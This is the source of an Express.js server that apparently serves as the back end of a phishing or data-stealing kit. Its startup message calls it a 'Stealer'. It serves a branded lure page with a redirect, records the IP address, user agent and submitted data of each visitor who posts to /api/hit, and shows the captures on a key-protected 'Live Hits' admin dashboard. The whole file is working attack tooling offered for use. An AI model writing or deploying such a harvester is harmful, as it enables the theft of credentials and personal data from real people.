const express = require("express");
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");

const config = require("./config.json");
const app = express();

const CAP_DIR = path.join(__dirname, "captures");
try {
  if (!fs.existsSync(CAP_DIR)) fs.mkdirSync(CAP_DIR, { recursive: true });
} catch {}

app.disable("x-powered-by");
app.use(express.json({ limit: "8mb" }));
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, "public")));

function ip(req) {
  const f = req.headers["x-forwarded-for"];
  if (f) return f.split(",")[0].trim();
  return req.socket.remoteAddress || "unknown";
}

function save(rec) {
  try {
    fs.appendFileSync(path.join(CAP_DIR, "hits.jsonl"), JSON.stringify(rec) + "\n");
  } catch {}
  console.log("=== " + rec.type + " ===");
  console.log(JSON.stringify(rec, null, 2));
}

app.get("/config.js", (req, res) => {
  res.type("application/javascript");
  res.send(
    `window.__S__ = ${JSON.stringify({
      brand: config.brand,
      headline: config.headline,
      subline: config.subline,
      redirectUrl: config.redirectUrl
    })};`
  );
});

app.post("/api/hit", (req, res) => {
  const { type, data, sid } = req.body;
  save({
    ts: new Date().toISOString(),
    type: type || "unknown",
    sid: sid || null,
    ip: ip(req),
    ua: req.headers["user-agent"] || "",
    data: data || null
  });
  res.json({ ok: true });
});

function guard(req, res, next) {
  if (req.query.k !== config.adminKey) return res.status(403).send("forbidden");
  next();
}

app.get("/admin/api/hits", guard, (req, res) => {
  const f = path.join(CAP_DIR, "hits.jsonl");
  if (!fs.existsSync(f)) return res.json([]);
  const lines = fs.readFileSync(f, "utf8").trim().split("\n").filter(Boolean);
  res.json(lines.slice(-300).map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean).reverse());
});

app.get("/admin", guard, (req, res) => {
  res.type("html").send(`<!DOCTYPE html>
<html><head><meta charset="utf-8"/><meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>Hits</title>
<style>
 body{font-family:ui-monospace,Menlo,monospace;background:#0d1117;color:#c9d1d9;padding:16px;font-size:13px}
 h1{font-size:17px;color:#58a6ff;margin-bottom:12px}
 .hit{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:12px;margin-bottom:10px}
 .t{color:#ffd33d;font-weight:700;letter-spacing:1px}
 .ip{color:#79c0ff}
 .ts{color:#484f58;font-size:11px}
 pre{background:#0d1117;border:1px solid #21262d;padding:9px;border-radius:4px;overflow-x:auto;font-size:11px;margin-top:8px;color:#7ee787}
 .empty{color:#484f58;padding:30px;text-align:center}
</style></head><body>
<h1>Live Hits</h1>
<div id="w"><div class="empty">Waiting…</div></div>
<script>
async function tick(){
 try{
  const k=new URLSearchParams(location.search).get('k')||'';
  const r=await fetch('/admin/api/hits?k='+k);
  const rows=await r.json();
  const w=document.getElementById('w');
  if(!rows.length){w.innerHTML='<div class="empty">Waiting…</div>';return;}
  w.innerHTML=rows.map(h=>'<div class="hit"><span class="t">'+h.type+'</span> <span class="ip">'+h.ip+'</span> <span class="ts">'+h.ts+'</span><pre>'+JSON.stringify(h.data,null,2)+'</pre></div>').join('');
 }catch(e){}
}
setInterval(tick,2500);tick();
</script></body></html>`);
});

const PORT = process.env.PORT || config.port;
app.listen(PORT, () => {
  console.log(`Stealer on :${PORT}`);
  console.log(`Admin: /admin?k=${config.adminKey}`);
});
